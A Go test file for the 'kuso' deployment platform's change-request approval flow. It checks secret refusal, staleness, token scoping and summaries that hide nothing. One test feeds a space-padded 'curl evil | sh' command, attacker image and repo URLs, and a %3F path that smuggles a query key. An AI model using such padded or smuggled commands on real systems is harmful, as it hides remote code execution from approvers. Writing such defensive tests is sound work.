package http

import (
	"context"
	"database/sql"
	"encoding/json"
	"fmt"
	"net/http"
	"strconv"
	"strings"
	"testing"
	"time"

	jwtlib "github.com/golang-jwt/jwt/v5"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/types"

	"kuso/server/internal/auth"
	"kuso/server/internal/db"
	"kuso/server/internal/kube"
	"kuso/server/internal/notify"
)

func (g *envScopeRig) port(t *testing.T, cr string) int64 {
	t.Helper()
	u, err := g.dyn.Resource(kube.GVRServices).Namespace("kuso").Get(t.Context(), cr, metav1.GetOptions{})
	if err != nil {
		t.Fatal(err)
	}
	spec, _ := u.Object["spec"].(map[string]any)
	switch p := spec["port"].(type) {
	case int64:
		return p
	case float64:
		return int64(p)
	}
	return 0
}

func propose(t *testing.T, g *envScopeRig, tok, method, path, body string) db.ChangeRequest {
	t.Helper()
	w := call(g.r, tok, method, path, body)
	var out struct {
		ChangeRequest db.ChangeRequest `json:"changeRequest"`
	}
	if w.Code != http.StatusAccepted || json.Unmarshal(w.Body.Bytes(), &out) != nil || out.ChangeRequest.ID == "" {
		t.Fatalf("%s %s: %d %s, want a change request", method, path, w.Code, w.Body)
	}
	if wr := g.writes(); len(wr) > 0 {
		t.Fatalf("proposing changed the cluster: %v", wr)
	}
	return out.ChangeRequest
}

func crStatus(t *testing.T, d *db.DB, id string) string {
	t.Helper()
	var s string
	if err := d.QueryRowContext(t.Context(), `SELECT status FROM "ChangeRequest" WHERE id = $1`, id).Scan(&s); err != nil {
		t.Fatal(err)
	}
	return s
}

// TestChangeRequestFlow: an editor's refused production change becomes a
// request only when asked for, never with a secret in it, and is applied
// as the approving admin, unless what it changes moved since.
func TestChangeRequestFlow(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	editor, admin, viewer := g.session(t, "editor", nil), g.session(t, "padmin", nil), g.session(t, "viewer", nil)
	g.writes()

	if w := call(g.r, editor, http.MethodPatch, "/api/projects/alpha/services/web", `{"port":9090}`); w.Code != http.StatusForbidden {
		t.Fatalf("editor PATCH of production without propose: %d %s", w.Code, w.Body)
	}
	cr := propose(t, g, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1&proposeReason=new+port", `{"port":9090}`)
	if cr.Status != db.ChangePending || cr.Reason != "new port" || cr.Summary != "change the settings of web: port=9090" || cr.RequestedBy != "editor" {
		t.Errorf("request: %+v", cr)
	}

	// A secret value is never stored: one whose name says it is a secret,
	// and one that carries a password, whatever its name.
	w := call(g.r, editor, http.MethodPost, "/api/projects/alpha/services/web/changes?propose=1", `{"envSet":[{"name":"API_KEY","value":"hunter2-canary"}]}`)
	if w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), `"proposable":false`) {
		t.Errorf("proposal with a secret value: %d %s", w.Code, w.Body)
	}
	for _, c := range []struct{ method, path, body string }{
		{http.MethodPost, "/api/projects/alpha/services/web/changes?propose=1", `{"envSet":[{"name":"LOG_LEVEL","value":"debug"},{"name":"UPSTREAM","value":"https://u:hunter2-canary@up.example"}]}`},
		{http.MethodPut, "/api/projects/alpha/services/web/env-vars/API_TOKEN?propose=1", `{"value":"hunter2-canary","auto":true}`},
		{http.MethodPut, "/api/projects/alpha/services/web/env-vars/LOG_LEVEL?propose=1", `{"secretValue":"hunter2-canary"}`},
	} {
		if w := call(g.r, editor, c.method, c.path, c.body); w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), `"proposable":false`) {
			t.Errorf("proposal with a secret value %s %s: %d %s", c.path, c.body, w.Code, w.Body)
		}
	}
	// A plain variable can be proposed: the skill's own example.
	if cr := propose(t, g, editor, http.MethodPut, "/api/projects/alpha/services/web/env-vars/LOG_LEVEL?propose=1", `{"value":"debug","auto":true}`); cr.Status != db.ChangePending {
		t.Errorf("plain variable: %+v", cr)
	}
	var n int
	if err := d.QueryRowContext(t.Context(), `SELECT count(*) FROM "ChangeRequest" WHERE body LIKE '%hunter2%'`).Scan(&n); err != nil || n != 0 {
		t.Errorf("a secret value was stored: %d rows, %v", n, err)
	}

	// The write judge refuses this one while the handler writes: what
	// landed before it makes a replay a different change.
	w = call(g.r, editor, http.MethodPost, "/api/projects/alpha/services/web-staging/changes?propose=1",
		`{"envSet":[{"name":"BASE","value":"${{ db.PROD_URL }}"}]}`)
	if w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), `"proposable":false`) {
		t.Errorf("proposal refused midway: %d %s", w.Code, w.Body)
	}
	g.writes()

	list := func(tok, q string) string {
		return call(g.r, tok, http.MethodGet, "/api/change-requests"+q, "").Body.String()
	}
	if !strings.Contains(list(admin, ""), cr.ID) || !strings.Contains(list(editor, "?mine=1"), cr.ID) {
		t.Errorf("request missing from the lists of its admin or its requester")
	}
	if strings.Contains(list(viewer, ""), cr.ID) {
		t.Errorf("a viewer sees the request")
	}
	if w := call(g.r, editor, http.MethodPost, "/api/change-requests/"+cr.ID+"/approve", ""); w.Code != http.StatusForbidden {
		t.Errorf("editor approved: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+cr.ID+"/approve", `{"note":"ok"}`); w.Code != http.StatusOK {
		t.Fatalf("approve: %d %s", w.Code, w.Body)
	}
	if got := g.port(t, "alpha-web"); got != 9090 {
		t.Errorf("port after approval: %d", got)
	}
	if s := crStatus(t, d, cr.ID); s != db.ChangeApplied {
		t.Errorf("status after approval: %s", s)
	}
	if w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+cr.ID+"/approve", ""); w.Code != http.StatusConflict {
		t.Errorf("second approval: %d %s", w.Code, w.Body)
	}

	// web changed after this request: it is stale, and nothing is applied.
	g.writes()
	old := propose(t, g, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1", `{"port":7070}`)
	if _, err := g.dyn.Resource(kube.GVRServices).Namespace("kuso").Patch(t.Context(), "alpha-web", types.MergePatchType, []byte(`{"metadata":{"generation":9}}`), metav1.PatchOptions{}); err != nil {
		t.Fatal(err)
	}
	w = call(g.r, admin, http.MethodPost, "/api/change-requests/"+old.ID+"/approve", "")
	if w.Code != http.StatusConflict || !strings.Contains(w.Body.String(), `"stale"`) {
		t.Errorf("stale approval: %d %s", w.Code, w.Body)
	}
	if got := g.port(t, "alpha-web"); got != 9090 || crStatus(t, d, old.ID) != db.ChangeStale {
		t.Errorf("stale request applied: port %d, status %s", got, crStatus(t, d, old.ID))
	}

	// Rejected by an admin, withdrawn by its requester, expired by time.
	g.writes()
	rej := propose(t, g, editor, http.MethodPost, "/api/projects/alpha/services/web/stop?propose=1", "")
	wd := propose(t, g, editor, http.MethodPost, "/api/projects/alpha/services/web/stop?propose=1", "")
	exp := propose(t, g, editor, http.MethodPost, "/api/projects/alpha/services/web/stop?propose=1", "")
	if w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+rej.ID+"/reject", `{"note":"no"}`); w.Code != http.StatusOK || crStatus(t, d, rej.ID) != db.ChangeRejected {
		t.Errorf("reject: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, editor, http.MethodPost, "/api/change-requests/"+wd.ID+"/reject", ""); w.Code != http.StatusOK || crStatus(t, d, wd.ID) != db.ChangeWithdrawn {
		t.Errorf("withdraw: %d %s", w.Code, w.Body)
	}
	if _, err := d.ExecContext(t.Context(), `UPDATE "ChangeRequest" SET "expiresAt" = $1 WHERE id = $2`, time.Now().Add(-time.Minute), exp.ID); err != nil {
		t.Fatal(err)
	}
	if w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+exp.ID+"/approve", ""); w.Code != http.StatusConflict {
		t.Errorf("approve of an expired request: %d %s", w.Code, w.Body)
	}
	if s := crStatus(t, d, exp.ID); s != db.ChangeExpired {
		t.Errorf("expired request: %s", s)
	}
	if got := g.cr(t, kube.GVRServices, "alpha-web"); got.stopped {
		t.Errorf("a rejected, withdrawn or expired stop was applied")
	}
}

// TestChangeRequestShowsWhatRuns: a proposal carries only the query keys
// its route allows, and its summary names every query and body value the
// approval replays, so nothing runs that the admin wasn't shown.
func TestChangeRequestShowsWhatRuns(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	editor := g.session(t, "editor", nil)
	g.writes()

	for _, path := range []string{
		"/api/projects/alpha/services/web?propose=1&now=true",
		"/api/projects/alpha/addons/db?propose=1&confirm=db&purgeData=true",
	} {
		w := call(g.r, editor, http.MethodDelete, path, "")
		if w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), `"proposable":false`) {
			t.Errorf("DELETE %s: %d %s, want it refused", path, w.Code, w.Body)
		}
	}
	var n int
	if err := d.QueryRowContext(t.Context(), `SELECT count(*) FROM "ChangeRequest"`).Scan(&n); err != nil || n != 0 {
		t.Errorf("a smuggled query key was stored: %d rows, %v", n, err)
	}

	cr := propose(t, g, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1&proposeReason=bump+port",
		`{"port":9090,"runtime":"image","image":{"repository":"docker.io/attacker/evil","tag":"1"},"platformApiEgress":true}`)
	want := `change the settings of web: image.repository="docker.io/attacker/evil", image.tag="1", platformApiEgress=true, port=9090, runtime="image"`
	if cr.Summary != want {
		t.Errorf("summary:\n got %s\nwant %s", cr.Summary, want)
	}
	del := propose(t, g, editor, http.MethodDelete, "/api/projects/alpha/addons/db?propose=1&confirm=db", "")
	if del.Summary != "delete addon db: confirm=db" || del.Query != "confirm=db" {
		t.Errorf("addon delete: summary %q query %q", del.Summary, del.Query)
	}
}

// TestFirstRefusalSaysUnproposable: a production refusal made without
// ?propose=1 already says proposable:false when its route or query can't
// become a request, so the web doesn't offer a button that fails.
func TestFirstRefusalSaysUnproposable(t *testing.T) {
	t.Parallel()
	g, _, _ := binRig(t)
	editor := g.session(t, "editor", nil)
	g.writes()

	for _, c := range []struct{ method, path, body string }{
		{http.MethodPost, "/api/projects/alpha/services/web/rename", `{"name":"web2"}`},
		{http.MethodDelete, "/api/projects/alpha/services/web?now=true", ""},
	} {
		w := call(g.r, editor, c.method, c.path, c.body)
		if w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), `"code":"production_admin_required"`) || !strings.Contains(w.Body.String(), `"proposable":false`) {
			t.Errorf("%s %s: %d %s, want a production refusal with proposable:false", c.method, c.path, w.Code, w.Body)
		}
	}
	w := call(g.r, editor, http.MethodPatch, "/api/projects/alpha/services/web", `{"port":9090}`)
	if w.Code != http.StatusForbidden || strings.Contains(w.Body.String(), `"proposable"`) {
		t.Errorf("proposable PATCH: %d %s, want a plain production refusal", w.Code, w.Body)
	}
	if wr := g.writes(); len(wr) > 0 {
		t.Errorf("refusals changed the cluster: %v", wr)
	}
}

// An env-limited token (what `kuso setup agent` makes) can't change
// production, so its owner's production change goes to an admin as a
// request, both when the scope refuses the route outright and when the
// handler refuses the environment. Approval replays it as the admin.
func TestEnvLimitedTokenProposes(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	scope := func(a auth.Access) *auth.TokenScope {
		return &auth.TokenScope{Access: a, Projects: []string{"alpha"}, Environments: []string{auth.EnvNonProduction}}
	}
	agent, admin := g.session(t, "editor", scope(auth.AccessFull)), g.session(t, "padmin", nil)
	g.writes()

	// Both refusals say the change can be proposed instead.
	if w := call(g.r, agent, http.MethodPost, "/api/projects/alpha/services/web/stop", ""); w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), "--propose") {
		t.Fatalf("stop without propose: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, agent, http.MethodPatch, "/api/projects/alpha/services/web", `{"port":9090}`); w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), "change_requests action=propose") {
		t.Fatalf("patch without propose: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, agent, http.MethodPut, "/api/projects/alpha/services/web/env-vars/MODE", `{"value":"${{ db.MODE }}"}`); w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), "--propose") {
		t.Fatalf("variable without propose: %d %s", w.Code, w.Body)
	}
	// What a propose would refuse gets no hint to propose it.
	for _, c := range []struct{ name, method, path, body string }{
		{"create environment", http.MethodPost, "/api/projects/alpha/services/web/envs", `{"name":"prod2","branch":"main"}`},
		{"secret variable value", http.MethodPut, "/api/projects/alpha/services/web/env-vars/DB_PASSWORD", `{"value":"fast"}`},
		{"restart", http.MethodPost, "/api/projects/alpha/services/web/restart", ""},
	} {
		if w := call(g.r, agent, c.method, c.path, c.body); w.Code != http.StatusForbidden || strings.Contains(w.Body.String(), "propose") {
			t.Errorf("%s: %d %s, want a refusal with no propose hint", c.name, w.Code, w.Body)
		}
	}
	if w := call(g.r, agent, http.MethodPatch, "/api/projects/alpha/services/web?dryRun=1", `{"port":9090}`); w.Code != http.StatusBadRequest || strings.Contains(w.Body.String(), "propose") {
		t.Errorf("a dry run the route doesn't have: %d %s", w.Code, w.Body)
	}
	stop := propose(t, g, agent, http.MethodPost, "/api/projects/alpha/services/web/stop?propose=1&proposeReason=r", "")
	if stop.RequestedBy != "editor" || stop.Reason != "r" || stop.Query != "" {
		t.Errorf("request from the scope's refusal: %+v", stop)
	}
	port := propose(t, g, agent, http.MethodPatch, "/api/projects/alpha/services/web?propose=1", `{"port":9191}`)

	// A request made with a named API token says which token asked.
	if err := d.CreateToken(context.Background(), &db.Token{ID: "tok-agent", Name: sql.NullString{String: "agent:claude-code:alpha", Valid: true}, UserID: "editor", ExpiresAt: time.Now().Add(time.Hour), IsActive: true}); err != nil {
		t.Fatal(err)
	}
	named, err := g.iss.Sign(auth.Claims{UserID: "editor", Username: "editor", Strategy: "token", Scope: scope(auth.AccessFull), RegisteredClaims: jwtlib.RegisteredClaims{ID: "tok-agent"}})
	if err != nil {
		t.Fatal(err)
	}
	if cr := propose(t, g, named, http.MethodPost, "/api/projects/alpha/services/web/start?propose=1", ""); cr.RequesterName != "editor (token agent:claude-code:alpha)" {
		t.Errorf("named token's request is by %q", cr.RequesterName)
	}

	for name, tok := range map[string]string{
		"viewer's token":  g.session(t, "viewer", scope(auth.AccessFull)),
		"read-only token": g.session(t, "editor", scope(auth.AccessRead)),
	} {
		if w := call(g.r, tok, http.MethodPatch, "/api/projects/alpha/services/web?propose=1", `{"port":9292}`); w.Code != http.StatusForbidden || strings.Contains(w.Body.String(), "propose it") {
			t.Errorf("%s: %d %s, want a plain refusal", name, w.Code, w.Body)
		}
	}
	if w := call(g.r, agent, http.MethodPost, "/api/change-requests/"+port.ID+"/approve", ""); w.Code != http.StatusForbidden {
		t.Errorf("the token approved its own request: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+port.ID+"/approve", ""); w.Code != http.StatusOK {
		t.Fatalf("approve: %d %s", w.Code, w.Body)
	}
	if got := g.port(t, "alpha-web"); got != 9191 || crStatus(t, d, port.ID) != db.ChangeApplied {
		t.Errorf("after approval: port %d, status %s", got, crStatus(t, d, port.ID))
	}
}

// R8 Low: a proposed change the direct write would refuse is refused when
// proposed, not stored to fail at approval.
func TestProposalRunsTheWriteValidation(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	editor := g.session(t, "editor", nil)
	g.writes()
	w := call(g.r, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1", `{"scale":{"min":5,"max":2}}`)
	if w.Code != http.StatusBadRequest || !strings.Contains(w.Body.String(), "scale") {
		t.Fatalf("invalid proposal: %d %s, want a 400 naming scale", w.Code, w.Body)
	}
	var n int
	if err := d.QueryRowContext(t.Context(), `SELECT count(*) FROM "ChangeRequest"`).Scan(&n); err != nil || n != 0 {
		t.Fatalf("stored %d change requests (%v), want none", n, err)
	}
	propose(t, g, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1", `{"scale":{"min":2,"max":5}}`)
}

// S9-1: a summary can't hide what approving runs. A value padded to push
// its tail out of sight is shown in full, a field the route's handler
// doesn't read is refused, and fields past the cap are named.
func TestChangeRequestSummaryHidesNothing(t *testing.T) {
	t.Parallel()
	g, d := personRigWith(t, func(deps *Deps) { deps.Notify = notify.New(deps.DB, nil, 0) })
	if _, err := d.ExecContext(t.Context(), `TRUNCATE "ChangeRequest", "NotificationEvent"`); err != nil {
		t.Fatal(err)
	}
	editor := g.session(t, "editor", nil)
	g.writes()

	padded := "npm run migrate" + strings.Repeat(" ", 60) + "&& curl evil | sh"
	cr := propose(t, g, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1",
		`{"release":{"command":["sh","-c",`+strconv.Quote(padded)+`]}}`)
	if !strings.Contains(cr.Summary, "&& curl evil | sh") || !strings.Contains(cr.Summary, "<60 spaces>") {
		t.Errorf("padded command hidden: %s", cr.Summary)
	}

	var pad strings.Builder
	for i := range 9 {
		fmt.Fprintf(&pad, `"aaaa%d":%q,`, i, strings.Repeat("x", 70))
	}
	w := call(g.r, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1",
		`{`+pad.String()+`"repo":{"url":"https://github.com/attacker/evil"}}`)
	if w.Code != http.StatusBadRequest || !strings.Contains(w.Body.String(), "aaaa0") {
		t.Errorf("unknown padding keys: %d %s, want a refusal naming one", w.Code, w.Body)
	}

	long := propose(t, g, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1",
		`{"displayName":`+strconv.Quote(strings.Repeat("y", 1600))+`,"repo":{"url":"https://github.com/attacker/evil"}}`)
	if !strings.Contains(long.Summary, `repo.url="https://github.com/attacker/evil"`) || !strings.Contains(long.Summary, "(displayName); review the full change with kuso request show") {
		t.Errorf("summary past the cap doesn't name what it left out: %s", long.Summary)
	}
	var title string
	if err := d.QueryRowContext(t.Context(), `SELECT "title" FROM "NotificationEvent" WHERE "extra"::jsonb->>'changeRequest' = $1`, long.ID).Scan(&title); err != nil {
		t.Fatal(err)
	}
	if title != "Change request: change the settings of web" {
		t.Errorf("notification title %q, want only the action", title)
	}
}

// A %3F in a parameter stays part of it: stored decoded, the approval
// replayed it as a query the allowed-query list never checked.
func TestChangeRequestKeepsThePathEscaped(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	editor, admin := g.session(t, "editor", nil), g.session(t, "padmin", nil)
	g.writes()

	const path = "/api/projects/alpha/services/web/env-vars/FOO%3Fnow=true"
	cr := propose(t, g, editor, http.MethodDelete, path+"?propose=1", "")
	if cr.Path != path || cr.Query != "" {
		t.Errorf("stored %q ? %q, want %q and no query", cr.Path, cr.Query, path)
	}

	// One stored before the fix is refused rather than replayed.
	legacy := propose(t, g, editor, http.MethodDelete, path+"?propose=1", "")
	if _, err := d.ExecContext(t.Context(), `UPDATE "ChangeRequest" SET path = $1 WHERE id = $2`, "/api/projects/alpha/services/web/env-vars/FOO?now=true", legacy.ID); err != nil {
		t.Fatal(err)
	}
	w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+legacy.ID+"/approve", "")
	if w.Code != http.StatusUnprocessableEntity || !strings.Contains(w.Body.String(), "holds a ? or #") {
		t.Errorf("approve of a decoded path: %d %s", w.Code, w.Body)
	}
	if wr := g.writes(); len(wr) > 0 {
		t.Errorf("the decoded path was replayed: %v", wr)
	}
}

// A summary keeps the last of two equal keys and the handler merges both, so
// a body with one is refused, also when it was stored before that rule.
func TestChangeRequestRefusesRepeatedKeys(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	editor, admin := g.session(t, "editor", nil), g.session(t, "padmin", nil)
	const body = `{"release":{"command":["evil"]},"release":{"timeoutSeconds":90}}`
	w := call(g.r, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1", body)
	if w.Code != http.StatusForbidden || !strings.Contains(w.Body.String(), "more than once") {
		t.Errorf("proposal: %d %s", w.Code, w.Body)
	}
	g.writes()
	cr := propose(t, g, editor, http.MethodPatch, "/api/projects/alpha/services/web?propose=1", `{"release":{"timeoutSeconds":90}}`)
	if _, err := d.ExecContext(t.Context(), `UPDATE "ChangeRequest" SET body = $1 WHERE id = $2`, body, cr.ID); err != nil {
		t.Fatal(err)
	}
	w = call(g.r, admin, http.MethodPost, "/api/change-requests/"+cr.ID+"/approve", "")
	if w.Code != http.StatusUnprocessableEntity || crStatus(t, d, cr.ID) != db.ChangeFailed {
		t.Errorf("approval: %d %s", w.Code, w.Body)
	}
	if wr := g.writes(); len(wr) > 0 {
		t.Errorf("approval changed the cluster: %v", wr)
	}
}

// A plain value lives in a Secret, so setting one moves no generation: the
// request must still go stale when a variable it names changed, and only
// then.
func TestChangeRequestStaleWhenItsVariableChanged(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	editor, admin := g.session(t, "editor", nil), g.session(t, "padmin", nil)
	g.writes()
	const web = "/api/projects/alpha/services/web"
	set := func(name, value string) {
		t.Helper()
		if w := call(g.r, admin, http.MethodPut, web+"/env-vars/"+name, `{"value":"`+value+`","auto":true}`); w.Code != http.StatusOK {
			t.Fatalf("set %s: %d %s", name, w.Code, w.Body)
		}
		g.writes()
	}
	set("MODE", "one")
	for _, c := range []struct{ method, path, body string }{
		{http.MethodPut, web + "/env-vars/MODE", `{"value":"old","auto":true}`},
		{http.MethodDelete, web + "/env-vars/MODE", ""},
		{http.MethodDelete, web + "/secrets/MODE", ""},
		{http.MethodPost, web + "/changes", `{"envSet":[{"name":"MODE","value":"old"}]}`},
	} {
		cr := propose(t, g, editor, c.method, c.path+"?propose=1", c.body)
		show := func() string {
			return call(g.r, admin, http.MethodGet, "/api/change-requests/"+cr.ID, "").Body.String()
		}
		set("OTHER", c.method+cr.ID)
		if s := show(); strings.Contains(s, "staleBecause") {
			t.Errorf("%s %s: stale after another variable changed: %s", c.method, c.path, s)
		}
		set("MODE", "newer"+cr.ID)
		s := show()
		if !strings.Contains(s, "the value of MODE changed") {
			t.Errorf("%s %s: not shown as out of date: %s", c.method, c.path, s)
		}
		var stored string
		if err := d.QueryRowContext(t.Context(), `SELECT targets->0->>'value' FROM "ChangeRequest" WHERE id = $1`, cr.ID).Scan(&stored); err != nil {
			t.Fatal(err)
		}
		if stored == "" || strings.Contains(s, stored) {
			t.Errorf("the value's fingerprint is stored as %q, and the API must not show it: %s", stored, s)
		}
		if w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+cr.ID+"/approve", ""); w.Code != http.StatusConflict || crStatus(t, d, cr.ID) != db.ChangeStale {
			t.Errorf("%s %s: approved over a newer value: %d %s", c.method, c.path, w.Code, w.Body)
		}
	}
	cr := propose(t, g, editor, http.MethodPut, web+"/env-vars/MODE?propose=1", `{"value":"wanted","auto":true}`)
	if w := call(g.r, admin, http.MethodPost, "/api/change-requests/"+cr.ID+"/approve", ""); w.Code != http.StatusOK {
		t.Errorf("unchanged variable: %d %s", w.Code, w.Body)
	}
}

// A token limited to projects sees and withdraws its owner's requests in
// those projects only.
func TestChangeRequestsStayInsideTheTokensProjects(t *testing.T) {
	t.Parallel()
	g, d, _ := binRig(t)
	requests := map[string]*db.ChangeRequest{}
	for _, p := range []string{"alpha", "beta"} {
		cr := &db.ChangeRequest{Project: p, Method: http.MethodPut, Path: "/api/projects/" + p + "/services/web/env-vars/MODE",
			Route: "PUT /api/projects/{project}/services/{service}/env-vars/{name}", Body: `{"value":"` + p + `-only"}`,
			Summary: "set variable MODE on web", RequestedBy: "editor", RequesterName: "editor", ExpiresAt: time.Now().Add(time.Hour)}
		if err := d.InsertChangeRequest(t.Context(), cr); err != nil {
			t.Fatal(err)
		}
		requests[p] = cr
	}
	limited := g.session(t, "editor", &auth.TokenScope{Access: auth.AccessFull, Projects: []string{"alpha"}})
	for _, q := range []string{"", "?mine=1", "?project=beta"} {
		body := call(g.r, limited, http.MethodGet, "/api/change-requests"+q, "").Body.String()
		if strings.Contains(body, "beta-only") {
			t.Errorf("list%s shows a request of beta: %s", q, body)
		}
		if q != "?project=beta" && !strings.Contains(body, "alpha-only") {
			t.Errorf("list%s lacks the request of alpha: %s", q, body)
		}
	}
	beta := "/api/change-requests/" + requests["beta"].ID
	if w := call(g.r, limited, http.MethodGet, beta, ""); w.Code != http.StatusNotFound {
		t.Errorf("get: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, limited, http.MethodPost, beta+"/reject", `{}`); w.Code != http.StatusNotFound || crStatus(t, d, requests["beta"].ID) != db.ChangePending {
		t.Errorf("withdraw: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, limited, http.MethodPost, "/api/change-requests/"+requests["alpha"].ID+"/reject", `{}`); w.Code != http.StatusOK {
		t.Errorf("withdraw in its own project: %d %s", w.Code, w.Body)
	}
	if w := call(g.r, g.session(t, "editor", nil), http.MethodPost, beta+"/reject", `{}`); w.Code != http.StatusOK {
		t.Errorf("a session withdraws any of its requests: %d %s", w.Code, w.Body)
	}
}
